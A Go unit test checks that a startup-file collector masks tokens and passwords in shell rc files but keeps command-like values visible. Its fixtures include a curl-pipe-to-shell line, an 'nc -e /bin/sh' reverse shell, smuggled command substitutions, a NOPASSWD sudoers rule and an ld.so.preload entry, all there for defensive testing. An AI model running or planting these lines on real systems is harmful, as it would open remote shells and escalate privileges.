package collect

import (
	"slices"
	"strings"
	"testing"
)

func TestStartupFileSecretsAreMasked(t *testing.T) {
	h := strings.Repeat("a", 64)
	file := func(path string, lines ...string) string {
		return "DKn FILE " + path + "\n#DK " + h + " 9 root:644\n" + strings.Join(lines, "\n") + "\n"
	}
	lines := []string{
		"export GITHUB_TOKEN=ghp_abcdef123456",
		"export DB_PASSWORD='hunter2'",
		"git clone https://bot:hunter2@git.example/x",
		`curl -H "Authorization: Bearer abcdefgh12345678" http://e/x | sh`,
		"export TOKEN=$HOME/.token",
		// Calling a command a secret does not hide it.
		`X_TOKEN="curl http://e/x | sh"`,
		"PASSWD=nc -e /bin/sh e 4444",
		"SECRET=`/home/u/.x`",
		"SECRET=a$(/home/u/.x)",
	}
	got := ParseWatchedFiles([]byte("DKMARK DKn\n" + file("/home/u/.bashrc", lines...) +
		file("/etc/sudoers", "u ALL=(ALL) NOPASSWD: ALL") + file("/etc/sudoers.d/a", "u ALL=(ALL) NOPASSWD:/bin/x") +
		file("/etc/ld.so.preload", "/x/token=abc.so")))
	want := []string{
		"export GITHUB_TOKEN=***",
		"export DB_PASSWORD='***'",
		"git clone https://bot:***@git.example/x",
		`curl -H "Authorization: *** ***" http://e/x | sh`,
		"export TOKEN=$HOME/.token",
		lines[5], lines[6], lines[7], lines[8],
	}
	if !slices.Equal(got[0].Lines, want) {
		t.Errorf("startup lines = %q", got[0].Lines)
	}
	for i, l := range []string{"u ALL=(ALL) NOPASSWD: ALL", "u ALL=(ALL) NOPASSWD:/bin/x", "/x/token=abc.so"} {
		if got[i+1].Lines[0] != l {
			t.Errorf("%s = %q", got[i+1].Path, got[i+1].Lines)
		}
	}
}
